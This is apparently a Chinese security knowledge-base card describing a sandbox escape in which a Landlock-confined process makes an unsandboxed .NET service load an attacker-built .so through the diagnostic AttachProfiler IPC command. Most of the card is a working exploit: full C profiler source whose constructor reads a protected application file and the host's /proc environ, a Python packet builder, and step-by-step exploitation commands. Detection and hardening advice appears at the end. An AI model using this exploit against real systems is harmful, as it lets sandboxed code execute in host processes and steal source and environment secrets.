---
id: binary-pwn-sandbox-escape-dotnet-attachprofiler-native-so-injection
title: 借 .NET 诊断口 AttachProfiler（0x03/0x01）让无沙箱宿主进程 dlopen 沙箱可写目录的 .so：Landlock 沙箱内编译 profiler 实现跨沙箱代码执行
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: dotnet-diagnostic-attachprofiler-native-so-sandbox-escape
tags:
- dotnet
- attachprofiler
- profiler
- native-so
- dlopen
- sandbox-escape
- landlock
- ipc
- unix-socket
- code-execution
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
verification:
  verified_by: verifier-V1547
  verified_at: '2026-12-25T18:53:50+08:00'
  notes: 已对照原文与截图（run_escape ACK r_set=0xff r_id=0x0、escape_proof.txt host_pid=11/srv_app_main_py_read=OK/proc_11_environ_read=OK bytes=780、/proc/11/maps 4 段 libescape.so、二次 attach HRESULT 0x8013136A CORPROF_E_PROFILER_ALREADY_ACTIVE）核对：AttachProfiler 报文布局、UTF-16 NUL 计数含终止符与 CORDIAGIPC_E_BAD_ENCODING(0x80131384)、DllGetClassObject/128 槽 COM 存根、编译参数与验证链均与原文一致，属已证实的跨沙箱代码执行逃逸（非 DoS）；dedup_review 与 process-environment 卡同 sink 不同 command/危害，边界成立。未在本机复跑。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-dotnet-attachprofiler-native-so-injection/
draft: false
kb_aliases:
- AttachProfiler 沙箱逃逸
- DOTNET_IPC_V1 0x03 0x01
- .NET 诊断套接字加载 so
- profilerPath dlopen 逃逸
- 最小 COM 存根 profiler
- CORDIAGIPC_E_BAD_ENCODING
- CORPROF_E_PROFILER_ALREADY_ACTIVE
- libescape.so 构造函数逃逸
---

## 一句话结论

在 Landlock ABI<9 沙箱内（`/srv/app/main.py`、`/proc/<pid>/environ` 直读均为 `EACCES`），只要沙箱有可写工作目录且宿主同 UID、同架构的 `.NET` 服务默认开着诊断口，攻击者可在沙箱内把 `escape_profiler.c` 编译成 `libescape.so`，向 `/tmp/dotnet-diagnostic-<pid>-<jiffies>-socket` 发送 `DOTNET_IPC_V1` 的 `AttachProfiler` 报文（CommandSet `0x03` / CommandId `0x01`，负载含超时、GUID、`profilerPath`、`clientData`）；无沙箱的宿主 `.NET` 进程按 `profilerPath` 执行 `dlopen()`，`.so` 的 `__attribute__((constructor))` 在宿主地址空间立即运行——读走被沙箱拒绝的 `/srv/app/main.py` 与宿主环境变量并写回共享工作目录，形成不依赖内核漏洞的完整沙箱逃逸。成功响应为 `r_set=0xFF, r_id=0x00`；重复 attach 返回 `CORPROF_E_PROFILER_ALREADY_ACTIVE`（`0x8013136A`）。

## 原理

- **为什么能跨出沙箱**：`AttachProfiler` 命令让宿主 `.NET` 进程自己加载并运行 `.so`。Landlock 是进程/线程自身的域约束，宿主进程未被 Landlock 限制，其 `dlopen()`、`open()`、读取 `/proc/<self>/environ` 都以宿主权限执行，沙箱子进程的文件规则对它无效。沙箱只负责：在工作目录写入/编译 `.so`，并对路径型诊断套接字发起 `connect()`（ABI<9 的文件规则拦不住，详见关联卡）。
- **AttachProfiler 报文**（20 字节头 + 负载）：

```text
header  = struct.pack("<14sHBBH", b"DOTNET_IPC_V1\x00", 20 + len(payload), 0x03, 0x01, 0)
payload = timeout_ms (uint32 LE)
        + guid_bytes (16 字节，uuid.UUID(guid).bytes_le，CLSID 小端混合布局)
        + path_chars (uint32 LE) + profilerPath (UTF-16LE，NUL 结尾，计数含终止符)
        + client_chars (uint32 LE) + clientData (UTF-16LE，本例为空)
```

- **最易踩的坑**：`.NET 8` 运行时的字符串解析要求 UTF-16 串以 NUL 结尾且长度计数**包含**终止符；否则宿主直接回 `CORDIAGIPC_E_BAD_ENCODING`（`0x80131384`）。因此 `path_utf16 = (profiler_path + "\x00").encode("utf-16-le")`，`path_chars = len(profiler_path) + 1`。
- **为什么 `.so` 要带最小 COM 存根**：`dlopen()` 之后运行时会按 COM 规范调用 `DllGetClassObject` → `CreateInstance` → `QueryInterface` → `InitializeForAttach` 等；缺导出符号或虚表为 NULL 可能令宿主进程异常退出。构造 128 槽静态 `g_prof_vtable`（前 3 槽放 `QueryInterface`/`AddRef`/`Release`，其余全部填 `noop_hr` 返回 0=`S_OK`）和 5 槽 `factory_vtable`（含 `CreateInstance` 返回 `g_prof_obj`），并导出 `DllGetClassObject` 返回 `S_OK`，就能让宿主无感知继续运行。构造函数在 `dlopen()` 返回前已先执行完毕。
- **成功判据链**：① 沙箱内直读 `/srv/app/main.py` 仍 `PermissionError (errno=13)`；② `attach` 返回 `r_set=0xFF, r_id=0x00`；③ 工作目录出现 `escape_proof.txt`，其中 `host_pid=11`（是宿主 PID 而非沙箱子进程）、`srv_app_main_py_read=OK` 并带 `/srv/app/main.py` 预览、`proc_11_environ_read=OK bytes=780`；④ `ps` 确认 PID 11 仍是原宿主 `.NET` 服务（未被替换/重启），`/proc/11/maps` 出现 4 段 `/tmp/job_work/libescape.so` 映射；⑤ 同进程再次 attach 返回 `CORPROF_E_PROFILER_ALREADY_ACTIVE`（第一次的 profiler 已驻留）；重启容器（新 PID 11、新套接字 `dotnet-diagnostic-11-1821222-socket`）重复一遍结果一致。

## 触发条件

- 沙箱运行于 Landlock ABI<9（实测 Linux 7.0.14 aarch64、ABI=8），且允许读写一个宿主可见的工作目录（如共享 `/tmp/job_work`）。
- 宿主是与沙箱同 UID（实测 `uid=10001`）、同架构（实测 `aarch64`）的 `.NET` 服务，默认诊断配置（`DOTNET_EnableDiagnostics` 未关），`/tmp/dotnet-diagnostic-<pid>-<jiffies>-socket` 存在且可路径型 `connect()`。
- 沙箱内可编译出同架构 `.so`（`gcc -shared -fPIC -O2 -ldl`，镜像默认无 gcc 时先用 `gcc libc6-dev` 补齐）；或上传预编译 `.so`。
- 宿主与沙箱处于同一挂载视图（`.so` 路径对宿主可见）和相同架构；未被拆 UID、独立 `/tmp` 挂载、seccomp 禁 `AF_UNIX` 或关闭诊断口阻断。

## 利用步骤

1. 侦察：`syscall(444, 0, 0, 1)` 得 ABI=8；`ls /tmp` 看 `dotnet-diagnostic-11-84871-socket` 与 `hsperfdata_*`；`ps -o pid,uid,comm,args` 找 `.NET` 宿主进程（`dotnet /opt/quote_service/quote_service.dll`，pid 11）；确认沙箱内直读 `/srv/app/main.py` 为 `EACCES`。
2. 在 `/tmp/job_work` 写 `escape_profiler.c`：构造函数写 proof 并读取 `/srv/app/main.py`、`/proc/11/environ`；补 `DllGetClassObject` 与 128 槽 COM 存根。
3. 编译：`gcc -shared -fPIC -O2 /tmp/job_work/escape_profiler.c -o /tmp/job_work/libescape.so -ldl`，`file` 确认 `ELF 64-bit LSB shared object, ARM aarch64`。
4. 写 `attach_profiler.py`（报文构造见 PoC）。可在沙箱外先发一次确认 ACK，再在受限子进程内走 `run_escape.py --mode with_abi6_scope --target-socket /tmp/dotnet-diagnostic-11-84871-socket --so /tmp/job_work/libescape.so`，确保 `connect`/`AttachProfiler` 发生在 Landlock 生效之后（`run_escape.py` 由父进程用只含 `PATH/HOME/LANG` 的干净环境拉起，子进程先 `apply_sandbox` 再发包；`import sandbox_check` 放在 `apply_sandbox` 之前完成）。
5. 验证闭环：`cat /tmp/job_work/escape_proof.txt`；`ps ... -p 11` 确认宿主未重启；`grep libescape /proc/11/maps` 应见 4 段；再跑一次 `attach_profiler.py` 得到 `CORPROF_E_PROFILER_ALREADY_ACTIVE`；重启容器换新套接字名重复复现。
6. 防御对照：关闭诊断口、独立 `/tmp` 挂载、拆 UID、seccomp-bpf 禁 `AF_UNIX` 四种方式分别得 `ENOENT`/`ENOENT`/`EACCES`/`EPERM`，且均不生成 `escape_proof.txt`。

## PoC

`escape_profiler.c` 关键部分（省略头文件）：

```c
// 1) 宿主 dlopen() 时立即执行的构造函数
__attribute__((constructor))
static void on_load_in_host(void) {
    FILE *proof = fopen("/tmp/job_work/escape_proof.txt", "w");
    if (!proof) return;
    fprintf(proof, "proof=landlock_abi8_path_unix_escape\n");
    fprintf(proof, "host_pid=%d\nhost_ppid=%d\nhost_uid=%d\n", getpid(), getppid(), getuid());
    FILE *src = fopen("/srv/app/main.py", "r");        // 沙箱内被 Landlock EACCES，宿主不受限
    if (src) {
        char buf[512]; size_t n = fread(buf, 1, sizeof(buf) - 1, src); buf[n] = '\0';
        fprintf(proof, "srv_app_main_py_read=OK\n%s\n", buf);
        fclose(src);
    }
    FILE *envf = fopen("/proc/11/environ", "rb");
    if (envf) {
        char eb[2048]; size_t en = fread(eb, 1, sizeof(eb) - 1, envf);
        fprintf(proof, "proc_11_environ_read=OK bytes=%zu\n", en);
        fclose(envf);
    }
    fclose(proof);
    chmod("/tmp/job_work/escape_proof.txt", 0644);
}

// 2) 最小 COM 存根：DllGetClassObject + factory/profiler 虚表，未实现槽位统一 noop_hr 返回 0 (S_OK)
static int noop_hr(void) { return 0; }
static void *g_prof_vtable[128];
static struct { void **vptr; } g_prof_obj = { g_prof_vtable };
// ... prof_qi/prof_addref/prof_release、factory_qi/addref/release/create_instance/lock_server ...
static void *g_factory_vtable[5] = { factory_qi, factory_addref, factory_release,
                                     factory_create_instance, factory_lock_server };
static struct { void **vptr; } g_factory = { g_factory_vtable };

__attribute__((constructor))
static void init_stub_vtables(void) {
    for (int i = 0; i < 128; i++) g_prof_vtable[i] = (void *)noop_hr;
    g_prof_vtable[0] = (void *)prof_qi; g_prof_vtable[1] = (void *)prof_addref;
    g_prof_vtable[2] = (void *)prof_release;
}

__attribute__((visibility("default")))
int DllGetClassObject(const void *rclsid, const void *riid, void **ppv) {
    if (!ppv) return (int)0x80004003u;   // E_POINTER
    *ppv = &g_factory;
    return 0;                            // S_OK
}
```

`attach_profiler.py` 发包核心：

```python
import socket, struct, uuid

def send_attach_profiler(sock_path, profiler_path, guid, timeout_ms=5000):
    guid_bytes = uuid.UUID(guid).bytes_le
    # .NET 8 要求 UTF-16 串以 NUL 结尾且长度计数包含终止符，否则 CORDIAGIPC_E_BAD_ENCODING (0x80131384)
    path_utf16 = (profiler_path + "\x00").encode("utf-16-le")
    path_chars = len(profiler_path) + 1
    client_data = ""
    client_utf16 = client_data.encode("utf-16-le")
    client_chars = len(client_data)

    payload = (struct.pack("<I", timeout_ms) + guid_bytes
               + struct.pack("<I", path_chars) + path_utf16
               + struct.pack("<I", client_chars) + client_utf16)
    header = struct.pack("<14sHBBH", b"DOTNET_IPC_V1\x00", 20 + len(payload), 0x03, 0x01, 0)
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM); s.settimeout(5.0)
    s.connect(sock_path); s.sendall(header + payload)
    hdr = s.recv(20)                              # magic, size, r_set, r_id, reserved
    magic, size, r_set, r_id, _ = struct.unpack("<14sHBBH", hdr)
    body = s.recv(max(0, size - 20)) if size > 20 else b""
    s.close()
    return magic, size, r_set, r_id, body         # 成功：r_set=0xFF, r_id=0x00；重复 attach：r_set=0xFF, r_id=0xFF + HRESULT 0x8013136A
```

本机未复跑（引用原文实验输出）。

## 变体与关联

- [[binary-pwn-sandbox-escape-landlock-abi8-pathname-unix-socket-blindspot]]：能让沙箱内 `connect()` 到路径型诊断套接字的前置边界缺陷（ABI<9；Linux 7.1/ABI v9 的 `LANDLOCK_ACCESS_FS_RESOLVE_UNIX` 才管）。
- [[binary-pwn-sandbox-escape-dotnet-diagnostic-ipc-process-environment]]：同一无认证诊断套接字的只读利用（`0x04/0x00 ProcessInfo`、`0x04/0x02 ProcessEnvironment`），不加载 `.so`；本卡是代码执行闭环。两者同 sink、不同 command 与不同最终危害。
- [[defense-hardening-landlock-sandbox-unix-socket-ipc-isolation]]：防御实测与巡检脚本。
- 变体：同一诊断口控制面的其他命令可作替代路径（原文列表，未在本卡展开）：`0x01/0x01 CreateCoreDump` 将堆内存转储到可达路径、`0x04/0x03 SetEnvironmentVariable`、`0x04/0x07 ApplyStartupHook`、`0x02/0x02-0x07 CollectTracing`。
- 变体：JVM 侧有同构的"同 UID 本地 Attach 口动态加载 Agent"暴露面（`hsperfdata_<user>/<pid>`、`.java_pid<pid>`，配 `-XX:+DisableAttachMechanism`/`-XX:-UsePerfData` 收敛）。
- 边界：宿主 `DOTNET_EnableDiagnostics=0` 或沙箱独立 `/tmp` 挂载 → `ENOENT`；沙箱改独立 UID → 路径型套接字 `EACCES`；seccomp-bpf 禁 `AF_UNIX` → `EPERM`；非同一挂载视图/不同架构时宿主无法加载该 `.so`。

## 检测与防御

- **关闭诊断口**：生产 `.NET` 服务设 `DOTNET_EnableDiagnostics=0`；JVM 加 `-XX:-UsePerfData -XX:+DisableAttachMechanism`。
- **隔离与降权**：沙箱使用独立 `/tmp` 挂载命名空间；沙箱与宿主拆 UID；seccomp-bpf 拦截 `socket(AF_UNIX, ...)`（`EPERM`，校验 `AUDIT_ARCH`、非预期架构 `KILL_PROCESS`，防 `int 0x80` 兼容绕过）。
- **内核修复**：Linux 7.1+（ABI v9）并在 Landlock `handled_access_fs` 显式加入 `LANDLOCK_ACCESS_FS_RESOLVE_UNIX`（`1ULL << 16`）。
- **检测**：`/proc/<pid>/maps` 出现来自可写目录（`/tmp` 等）的 `.so` 映射；宿主进程 `/proc/<pid>/maps` 中出现与工作目录同名的 `.so`；工作目录新出现 `.so` 与证明文件；`/tmp` 下存在 `dotnet-diagnostic-*-socket`；对诊断套接字异常 `connect()` 与 `DOTNET_IPC_V1` 头（`command_set=0x03, command_id=0x01`）做审计；`/proc/self/status` 的 `Seccomp: 2` 不等于已拦 `AF_UNIX`，需实测 `socket(AF_UNIX)` 是否 `EPERM`。
